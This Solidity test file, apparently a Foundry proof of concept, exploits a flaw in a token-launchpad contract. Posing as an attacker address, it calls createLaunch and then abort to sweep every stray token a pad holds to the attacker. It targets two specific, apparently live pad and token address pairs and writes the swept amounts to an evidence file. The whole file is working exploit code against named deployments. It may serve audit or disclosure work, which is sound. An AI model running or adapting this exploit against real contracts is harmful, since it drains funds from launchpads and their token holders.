// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm2 {
    function writeFile(string calldata path, string calldata data) external;
    function prank(address msgSender) external;
}
interface IERC20S {
    function balanceOf(address) external view returns (uint256);
}
interface IPad {
    struct CreateParams {
        address token; string name; string symbol; uint256 supply; bytes32 vanitySalt;
        uint64 startMcapUsd8; uint64 gradMcapUsd8; uint16 startTaxBps; uint16 taxDecayPerMinuteBps;
        bool sellsEnabled; uint32 bufferSecs; uint8 unsoldMode; bool eoaOnly; bool openEnded;
        uint16 postTaxBps; uint8 bondVenue; uint32 maxBuyPpm;
    }
    function createLaunch(CreateParams calldata p) external payable returns (uint256 id, address token);
    function abort(uint256 id) external;
    function launchCount() external view returns (uint256);
}
contract StraySweepCheck {
    Vm2 constant vm = Vm2(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ATTACKER = 0x0000000000000000000000000000000000001234;
    function _params(address tok) internal pure returns (IPad.CreateParams memory p) {
        p.token = tok; p.startMcapUsd8 = 1e11; p.gradMcapUsd8 = 5e12;
        p.startTaxBps = 1000; p.taxDecayPerMinuteBps = 100; p.sellsEnabled = false;
    }
    function _sweep(address pad, address tok, string memory label) internal returns (uint256 got) {
        uint256 before = IERC20S(tok).balanceOf(ATTACKER);
        uint256 padBal = IERC20S(tok).balanceOf(pad);
        vm.prank(ATTACKER);
        (uint256 id,) = IPad(pad).createLaunch(_params(tok));
        vm.prank(ATTACKER);
        IPad(pad).abort(id);
        got = IERC20S(tok).balanceOf(ATTACKER) - before;
        require(got == padBal && got > 0, "sweep mismatch");
        require(IERC20S(tok).balanceOf(pad) == 0, "pad residue");
        string memory line = string.concat(label, " pad=", _hex(pad), " token=", _hex(tok), " swept=", _str(got), "\n");
        vm.writeFile("evidence/stray_sweep_result.txt", line);
    }
    function test_live_stray_sweep_pepons() public {
        _sweep(0x0c3b4EDED41696eFF0ed70841f132B519d81c947, 0xD2a577E92438Fd0c1F2485f4FB91B9F866EB1E6C, "PEPONS");
    }
    function test_live_stray_sweep_nvda() public {
        _sweep(0xEe96d955d5634813374ecE4C74F2C0ff71B1F9fB, 0x5DD716Fe12275B69f04b26bEeca343843C8e3539, "NVDA");
    }
    function _str(uint256 v) internal pure returns (string memory) {
        if (v == 0) return "0";
        uint256 n; uint256 t = v; while (t != 0) { n++; t /= 10; }
        bytes memory b = new bytes(n); while (v != 0) { n--; b[n] = bytes1(uint8(48 + v % 10)); v /= 10; }
        return string(b);
    }
    function _hex(address a) internal pure returns (string memory) {
        bytes16 s = "0123456789abcdef"; bytes20 x = bytes20(a); bytes memory o = new bytes(42);
        o[0]="0"; o[1]="x"; for (uint256 i=0;i<20;i++){ o[2+i*2]=s[uint8(x[i]>>4)]; o[3+i*2]=s[uint8(x[i]&0x0f)]; }
        return string(o);
    }
}
